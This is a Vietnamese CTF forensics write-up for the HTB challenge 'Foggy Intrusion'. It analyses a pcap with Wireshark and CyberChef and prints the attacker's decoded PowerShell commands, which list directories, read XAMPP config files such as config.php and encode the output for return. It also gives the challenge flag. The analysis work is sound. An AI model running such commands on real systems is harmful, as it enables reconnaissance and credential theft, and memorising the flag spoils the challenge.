---
title: "Foggy Intrusion"
description: "On a fog-covered Halloween night, a secure site experienced unauthorized access under the veil of darkness. With the world outside wrapped in silence, an..."
pubDate: 2026-04-02
lang: vi
category: writeup
ctf: "HTB Forensics"
difficulty: "Easy"
tags:
  - "Writeup"
  - "Forensics"
  - "HTB"
  - "Easy"
cover: "/images/covers/htb.jpg"
---

### 1. Analysis
* **Given:** một file pcap tên `capture.pcap`
* **Description:** Vào một đêm Halloween bị bao phủ bởi sương mù, một trang web bảo mật đã bị truy cập trái phép trong màn đêm. Khi thế giới chìm trong im lặng, một kẻ xâm nhập đã vượt qua các lớp bảo mật và kiểm soát các phần nhạy cảm, để lại những manh mối tuy có thể lần theo nhưng cũng đầy rối rắm trong log.
* **Hints:**   
    * Không có gợi ý

### 2. Investigation
#### FOGGY FOR THE BLINDFODED
Đề cho ta một file pcap, mở bằng `Wireshark` để phân tích.

Mở file pcap lên, đầu tiên mình xem `Protocol Hierarchy` để tìm giao thức đáng ngờ, như bạn thấy tỷ lệ gói tin `HTTP` khá cao:

![](/images/posts/foggy-intrusion/2026-03-27_00-21.png)

Follow một vài `HTTP stream`, ở stream 3 ta thấy các **POST** request bất thường chứa payload khả nghi:

![](/images/posts/foggy-intrusion/2026-03-27_00-22.png)

Có một vài chuỗi mã hóa base64, dùng CyberChef xem chúng là gì:

![](/images/posts/foggy-intrusion/2026-03-27_00-23.png)

```powershell
powershell.exe -C "$output = Get-ChildItem -Path C:; 
$bytes = [Text.Encoding]::UTF8.GetBytes($output); 
$compressedStream = [System.IO.MemoryStream]::new(); 
$compressor = [System.IO.Compression.DeflateStream]::new($compressedStream, [System.IO.Compression.CompressionMode]::Compress); $compressor.Write($bytes, 0, $bytes.Length); 
$compressor.Close(); 
$compressedBytes = $compressedStream.ToArray(); 
[Convert]::ToBase64String($compressedBytes)"
```

Đây là một script PowerShell dùng để encode dữ liệu gửi về máy attacker. Còn 4 request nữa trông tương tự như vậy, sau mỗi request là một response từ `http://halloweencorp.htb/dashboard/`. Các script này đều dùng cùng cách encode, chỉ thay đổi đúng câu lệnh mà attacker gửi qua. Lần lượt chúng là:
```ps1
powershell.exe -C $output = Get-ChildItem -Path C:; 
powershell.exe -C $output = Get-ChildItem -Path C:\xampp;
powershell.exe -C $output = Get-Content -Path C:\xampp\properties.ini;
powershell.exe -C $output = Get-Content -Path C:\xampp\htdocs\config.php;
powershell.exe -C $output = whoami;
```

Ta có thể dễ dàng decode output của các lệnh đó trong CyberChef:

![](/images/posts/foggy-intrusion/2026-03-27_00-25.png)

## 3. Solution
1. **Kết quả:** Flag là `HTB{f06_d154pp34r3d_4nd_fl46_w4s_f0und!}`
